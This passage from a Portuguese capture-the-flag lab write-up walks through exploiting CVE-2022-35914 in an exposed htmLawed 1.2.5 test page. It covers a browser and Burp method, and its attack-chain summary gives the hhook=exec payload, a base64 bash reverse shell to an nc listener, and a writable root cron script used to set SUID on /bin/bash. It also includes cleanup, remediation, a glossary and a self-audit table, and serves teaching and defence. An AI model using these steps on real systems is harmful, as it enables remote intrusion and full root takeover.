> passos de navegador/DevTools/Burp abaixo, salvo onde há saída real citada, são
> **alternativa didática — não foram executados nesta sessão**. Onde aparece saída real
> (ex: o HTML dos campos do formulário, o `token`), ela veio do `curl` que *foi* executado e
> serve para você reconhecer a mesma informação na tela.

### Ferramentas GUI (opcionais) usadas neste apêndice

| Ferramenta | Objetivo |
|------------|----------|
| Firefox (ou qualquer navegador) | Abrir a página de teste e ver/preencher o formulário |
| DevTools do navegador (`F12`) + View Source (`Ctrl+U`) | Ler `token`, cookie `sid` e os nomes reais dos campos sem `curl`/`grep` |
| Burp Suite (Community serve) | Interceptar o POST do formulário e reenviá-lo à vontade pelo **Repeater** |

### A.1 — Ver a aplicação (equivale ao `whatweb`/`curl -sI`)

**Objetivo:** confirmar visualmente o que é a aplicação. Abra no navegador:

```
http://192.168.134.190/
```

**O que observar na tela:** o cabeçalho **"HTMLAWED 1.2.5 TEST"** no topo (o mesmo
`http-title` do nmap), e três blocos: uma caixa **Input** (onde se cola o HTML de teste), um
painel de **Settings/configuração** (com dezenas de campos) e uma área **Output**. A própria
aba do navegador mostra o título `htmLawed (1.2.5) test`. Isto substitui o `whatweb`: a versão
está impressa na página.

### A.2 — Achar o campo vulnerável pela tela (equivale ao `grep` por "hook" no HTML)

**Objetivo:** a lição P5 do meu método diz *"o nome real do campo pode diferir do documentado"*.
Na GUI isso se resolve com **Inspecionar Elemento**. No painel de configuração há um campo
rotulado **"hook"** com a ajuda *"name of hook function"*. Clique com o botão direito nele →
**Inspecionar** (ou `F12` e navegue no HTML).

**Saída real** (este HTML *foi* capturado via `curl` na exploração e é exatamente o que o
Inspecionar mostra na tela):

```html
<li>hook: <input type="text" size="25" name="hhook" value="" />
    <span class="help">name of hook function</span></li>
<li>hook_tag: <input type="text" size="25" name="hhook_tag" value="" />
    <span class="help">name of hook function for tags</span></li>
```

**O que observar:** o rótulo visível é **"hook"**, mas o atributo `name` do input é **`hhook`**
(com dois "h"). É por isso que o POST usa `hhook=exec`, e não `hook=exec`. Sem inspecionar o
elemento, alguém tentaria o nome errado e o exploit falharia silenciosamente. **Este é o maior
ganho da GUI aqui:** você *vê* o nome real do campo em vez de adivinhar.

### A.3 — Pegar `token` e `sid` pelo navegador (equivale ao `curl -c` + `grep`)

**Objetivo:** o formulário exige um `token` (campo oculto) e o cookie `sid`. Na GUI:

- **Token** → `Ctrl+U` (ver código-fonte) e procure (`Ctrl+F`) por `name="token"`. O valor de
  32 caracteres hex está no atributo `value`. **Saída real** de um carregamento (o que você
  veria no fonte):

  ```html
  <input type="hidden" name="token" id="token" value="d58afbe810f306ca71809c0d7e0df694" />
  ```

- **Cookie `sid`** → `F12` → aba **Storage / Armazenamento** → **Cookies** →
  `http://192.168.134.190` → copie o valor de `sid`. (Alternativa: aba **Network/Rede**,
  recarregue a página e leia o header `Set-Cookie` da resposta — foi o mesmo `Set-Cookie:
  sid=...` que vimos no `curl -sI` da Fase 2.)

**O que observar:** o `token` muda a cada recarga da página e precisa casar com o `sid` da
**mesma** sessão. Se você copiar o token de uma aba e o cookie de outra, o POST é rejeitado —
o mesmo motivo pelo qual, no CLI, capturo os dois no mesmo `curl`.

### A.4 — Disparar o exploit pela GUI

Duas formas, da mais simples à mais robusta:

**Forma 1 — direto no formulário (didática, mostra a limitação do exploit cego):**
1. No campo **hook** digite `exec`.
2. Na caixa **Input** (o `text`) cole o comando, ex: o reverse shell da Fase 4.
3. Clique no botão de processar/enviar.
4. **O que observar:** a área **Output** volta **vazia**. Isso *é* o comportamento esperado —
   `exec()` não devolve a saída para a página (o exploit é **cego**, como explicado na Fase 3).
   Ou seja: pela GUI você chega exatamente à mesma parede e à mesma conclusão do CLI — precisa
   de um canal externo (o listener `nc` da Fase 4 recebe o reverse shell mesmo com o Output em
   branco).

**Forma 2 — Burp Suite Repeater (recomendada para GUI):**

⚠️ Envia comandos ao alvo — mesmo peso do `curl` da Fase 4.

1. Configure o Firefox para usar o proxy `127.0.0.1:8080` (Burp).
2. Com o **Intercept ligado**, envie o formulário uma vez; o Burp captura o `POST /index.php`.
3. Botão direito na requisição → **Send to Repeater**.
4. No Repeater, edite os parâmetros do corpo: `hhook=exec` e
   `text=echo <BASE64> | base64 -d | bash` (o mesmo payload da Fase 4). O `token` e o `sid`
   já vêm preenchidos na requisição capturada.
5. Clique **Send**.

**Por que o Burp é melhor que o formulário puro aqui:** o `token` expira a cada carga de
página; no Repeater você **reenvia quantas vezes quiser** e, se der `token` inválido, é só
recarregar a página uma vez, capturar o novo POST e repetir. É o equivalente visual ao meu
laço `curl` que rebusca `token`+`sid` a cada disparo. O Burp também deixa você *ver* o corpo
exato da requisição e da resposta lado a lado — ótimo para entender o que está sendo enviado.

### A.5 — Recebendo o resultado

O reverse shell / a exfiltração continuam chegando no **listener `nc` em um terminal** — isso
não tem equivalente "só GUI", porque o dado sai do alvo por um socket TCP, não pela página.
Quem quiser um listener mais amigável pode usar o **pwncat-cs** (dá histórico, upload/download
e estabilização de PTY automática), mas o `nc -lnvp 4455` da Fase 4 é suficiente. O ponto-chave:
**o navegador dispara o gatilho; o output aparece fora do navegador.**

### Mapa rápido CLI ↔ GUI

| Passo | CLI (o que foi feito) | GUI equivalente |
|-------|------------------------|-----------------|
| Fingerprint | `whatweb` / `curl -sI` | Abrir a página; ler título e cabeçalho "TEST" |
| Nome real do campo | `grep -i "hook" no HTML` | Botão direito → Inspecionar no campo "hook" (→ `name="hhook"`) |
| Pegar token | `grep -oE '[a-f0-9]{32}'` | `Ctrl+U` → buscar `name="token"` |
| Pegar sid | `curl -c` + `awk` | `F12` → Storage → Cookies |
| Enviar exploit | `curl --data-urlencode` | Preencher o form **ou** Burp Repeater |
| Ver output | Listener `nc` | Listener `nc` / pwncat (não é GUI) |

---

## Limpeza

Boas práticas de pós-exploração (numa avaliação real, sempre reverter o ambiente):

⚠️ Comandos que alteram o alvo — executados NO ALVO com o shell root:

```bash
# 1) restaurar o cleanup.sh ao conteúdo original (limpeza de logs do Apache)
printf '#!/bin/bash\n\nrm -rf /var/log/apache2/error.log\nrm -rf /var/log/apache2/access.log\n' > /var/www/cleanup.sh
# 2) remover o bit SUID que adicionei ao /bin/bash
chmod u-s /bin/bash
```

No atacante, encerrar os listeners:

```bash
pkill -f "nc -lnvp 4455"; pkill -f "nc -lnvp 4456"
```

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|-----------------|-----------|----------|
| RCE via htmLawed (CVE-2022-35914) | A **página de teste** do htmLawed está exposta em produção e o parâmetro `hook`/`hhook` chama qualquer função PHP (`call_user_func`) sem allow-list, permitindo `exec`/`system` | Remover a página de teste (`htmLawedTest.php`/lógica no `index.php`) de servidores acessíveis; atualizar para htmLawed ≥ 1.2.6, que restringe funções de hook; nunca deixar código de exemplo/teste em produção |
| Privesc via cron + `cleanup.sh` | Um script executado pelo **root via cron** pertence a um usuário de baixo privilégio (`www-data`) e é gravável por ele | Scripts executados por cron do root devem ser de propriedade **root:root** com permissão `755` (ou `700`), nunca graváveis por serviços; não colocar scripts administrativos dentro do web root |
| SUID abusável | `/bin/bash` pôde receber SUID porque o root executou código controlado pelo atacante | Consequência das duas falhas acima — some quando o cron para de rodar arquivos graváveis por terceiros. Monitorar mudanças de SUID (`auditd`) |

---

## Glossário

| Termo | Significado |
|-------|-------------|
| **htmLawed** | Biblioteca PHP para sanitização/higienização de HTML (defesa anti-XSS) |
| **CVE** | Common Vulnerabilities and Exposures — identificador público de uma vulnerabilidade |
| **NVD** | National Vulnerability Database — base do NIST que detalha cada CVE |
| **RCE** | Remote Code Execution — executar comandos arbitrários no servidor remoto |
| **RCE cego (blind)** | RCE cujo resultado não volta na resposta; exige canal secundário (reverse shell/exfil) |
| **hook** | Função que uma biblioteca chama em um ponto de extensão; aqui, o nome de função PHP abusado |
| **`call_user_func`** | Função PHP que chama outra função pelo nome (string) — o mecanismo abusado na CVE |
| **XSS** | Cross-Site Scripting — injeção de script no navegador de outra vítima (o que o htmLawed tenta prevenir) |
| **reverse shell** | Shell em que o *alvo* conecta de volta ao atacante (útil quando o alvo está atrás de firewall de entrada) |
| **`/dev/tcp/IP/PORTA`** | Pseudo-dispositivo do bash que abre um socket TCP — base do reverse shell sem ferramentas extras |
| **PTY / job control** | Terminal interativo; um shell de `nc` não tem PTY completo, daí os avisos de "no job control" |
| **exfiltração** | Enviar dados de dentro do alvo para fora (aqui, canalizando a saída para um `nc` do atacante) |
| **cron** | Agendador de tarefas do Linux; executa comandos em horários definidos, muitas vezes como root |
| **crontab do root** | Arquivo de agendamento pessoal do root (`/var/spool/cron/crontabs/root`), ilegível por outros usuários |
| **SUID** | Set-User-ID: bit de permissão que faz um binário rodar com o UID do **dono** (não de quem executa) |
| **`chmod u+s`** | Liga o bit SUID para o dono do arquivo |
| **EUID** | Effective User ID — a identidade que o kernel usa para decisões de permissão (diferente do UID real) |
| **`bash -p`** | Inicia o bash preservando o EUID privilegiado, sem rebaixar (essencial para explorar bash SUID) |
| **base64** | Codificação texto-seguro de dados binários/arbitrários; usada para o payload sobreviver ao transporte |
| **NSE** | Nmap Scripting Engine — scripts do nmap (ex: `http-title`) executados com `-sC` |
| **shebang** | A linha `#!/bin/bash` no topo de um script que diz qual interpretador usar |
| **www-data** | Usuário de baixo privilégio sob o qual o Apache roda no Debian |

---

## Checklist — o que sempre observar

- [ ] **`http-title` do nmap** já entrega aplicação + versão? → vá direto ao CVE, pule o ferox.
- [ ] Página com nome **"test"/"demo"/"example"** exposta? → quase sempre é vetor (código de teste em produção).
- [ ] Formulário protegido por **token + cookie**? → capture ambos frescos, da mesma sessão, antes do POST.
- [ ] Exploit voltou **resposta vazia**? → provavelmente é **cego**; troque para reverse shell / exfil por `nc`.
- [ ] Codifique payloads complexos em **base64** (`echo -n | base64 -w0`) para atravessar HTTP intacto.
- [ ] Primeiro reflexo pós-shell: **`sudo -l`**, depois **cron**, depois **arquivos graváveis pelo meu usuário**.
- [ ] Um **script gravável por mim, executado por processo mais privilegiado** (cron root) = privesc quase certa.
- [ ] Antes/depois de um payload de cron, **compare o estado** (ex: `ls -la /bin/bash`) para *comprovar* a execução.
- [ ] Bash SUID → sempre **`bash -p`** (sem `-p`, o privilégio é descartado).
- [ ] Flags OffSec são **`local.txt`/`proof.txt`** (não `user.txt`/`root.txt`); rode `find / -name "*.txt"`.

---

## Cadeia de exploração resumida

```
nmap -p-  →  22,80 abertas
  │
nmap -sC -sV  →  http-title: htmLawed (1.2.5) test  ← página de teste exposta
  │
curl -sI + whatweb  →  confirma htmLawed 1.2.5, cookie sid, endpoint /index.php
  │
CVE-2022-35914  →  POST /index.php  {token, sid, hhook=exec, text=<payload>}
  │                  (RCE CEGO → precisa de canal externo)
  │
reverse shell (bash /dev/tcp, base64) + nc -lnvp 4455  →  www-data@law
  │
enum: sudo -l (fechado) · /etc/crontab (padrão) · /var/www/cleanup.sh  ← dono www-data, gravável!
  │                                                    (root o executa via cron)
local.txt  →  09d1dbca03f9d271ab3846fe967783aa
  │
printf 'chmod u+s /bin/bash' > /var/www/cleanup.sh   ← reescreve o script
  │
espera cron  →  ls -la /bin/bash: -rwsr-xr-x  ← SUID confirmado (root executou)
  │
/bin/bash -p  →  euid=0(root)
  │
proof.txt  →  a976479e64f5606c0738b9d93cc903cf
```

---

## Resultado da auditoria do writeup

Protocolo de auditoria (Blocos A–F) aplicado antes da entrega:

| Bloco | Item | Status | Ação tomada |
|-------|------|--------|-------------|
| A | A1 Frontmatter YAML | ✅ | Presente (tags, alvo, servico, cve, nivel, status) |
| A | A2 Índice navegável | ✅ | Presente com âncoras por fase |
| A | A3 Pré-requisitos antes da Fase 1 | ✅ | Tabela de ferramentas + IPs |
| A | A4 Seção "Como pensar" | ✅ | Diagrama da cadeia antes dos comandos |
| A | A5 Glossário | ✅ | Presente ao final |
| A | A6 Checklist final | ✅ | "O que sempre observar" |
| A | A7 Causa-raiz + correção | ✅ | Tabela por vulnerabilidade |
| B | B1 Frases-gatilho de decisão | ✅ | "Decisão"/"hipótese" sempre precedidas de comando+saída real |
| B | B2 Variáveis de shell no corpo | ✅ | Valores reais (192.168.134.190, 192.168.45.240); só o IP do atacante marcado como ajustável nos pré-requisitos |
| B | B3 Saídas truncadas | ✅ | **Corrigido:** adicionadas notas explícitas "(Saída condensada — a real é maior)" após os blocos de `sudo -l`/`crontab` (Fase 5) e `ls /root` (Fase 7), detalhando o que foi cortado |
| B | B4 Tabela de parâmetros por comando | ✅ | Toda ferramenta/comando novo tem tabela |
| B | B5 Caminhos sem `ls`/`find` anterior | ✅ | `local.txt`/`proof.txt` revelados por `find`/`ls` antes do `cat` |
| B | B6 Scripts externos sem conteúdo | ✅ | `cleanup.sh` mostrado integralmente antes/depois; sem scripts externos ocultos |
| B | B7 Comandos destrutivos sem aviso | ✅ | `> /var/www/cleanup.sh`, `chmod u+s` marcados com ⚠️ inline |
| B | B8 Fontes externas sem URL | ✅ | NVD e caminho do módulo Metasploit com URL/caminho completo |
| B | B9 Operadores de shell não explicados | ✅ | `\|`, `>`, `2>&1`, `2>/dev/null`, `&`, `-n`, `-w0`, `base64 -d`, `{ }` explicados |
| B | B10 Payload remoto como comando local | ✅ | Todos os blocos do alvo rotulados "Payload executado NO ALVO" |
| B | B11 Callback só após transformação | ✅ | Output bruto do `nc` mostrado como recebido |
| B | B12 Artefatos aparecendo prontos | ✅ | Payload base64 e cleanup.sh: origem, conteúdo e verificação mostrados |
| B | B14 Valores ambientais sem origem | ✅ | IP do atacante descoberto via `ip addr show tun0` com saída real |
| C | C1/C2 Glossário cobre termos | ✅ | SUID, EUID, RCE, hook, call_user_func, cron, base64, NSE, PTY etc. incluídos |
| D | D1 Linearidade | ✅ | Nenhuma seção usa artefato criado depois |
| D | D2 Flag precedida de ls/find | ✅ | Ambas as flags reveladas por enumeração antes do `cat` |
| D | D3 Ordem do transporte | ✅ | Listener e payload de transporte mostrados antes de interpretar a saída |
| E | E1 "Objetivo:" na 1ª aparição da ferramenta | ✅ | nmap, curl, whatweb, nc têm linha Objetivo |
| E | E2 Pré-requisitos × comandos | ✅ | Todas as ferramentas listadas são usadas e explicadas |
| F | F1–F4 Auditoria humana / pensamento ofensivo | ✅ | Máquina de execução, hipótese→teste→decisão e explicação por camada presentes |
| Extra | Apêndice A (GUI) marcado como alternativa didática | ✅ | Passos de navegador/DevTools/Burp rotulados "não executados nesta sessão" (regra 15/B6); apenas HTML dos campos e `token` citam saída real, oriunda do `curl` efetivamente rodado |
| Extra | Ferramentas GUI têm "Objetivo:" (E1) | ✅ | Firefox, DevTools e Burp introduzidos com tabela de objetivo no início do apêndice |

**Conclusão da auditoria:** todos os itens ✅ — writeup considerado pronto.

### Aprimoramentos aplicados nesta revisão

1. **Notas de truncamento (B3)** — os pontos com `...` no `sudo -l`/`crontab` e no `ls /root`
   agora têm aviso explícito do que foi condensado, em vez de assumir "contexto óbvio".
2. **Apêndice A — exploração pela interface gráfica** — mapeia cada passo do CLI ao equivalente
   no navegador (Inspecionar Elemento para achar `name="hhook"`, `Ctrl+U` para o `token`,
   DevTools→Cookies para o `sid`, formulário/Burp Repeater para disparar), mantendo o formato
   Objetivo → passo → o que observar → por quê, e marcando honestamente o que não foi executado.
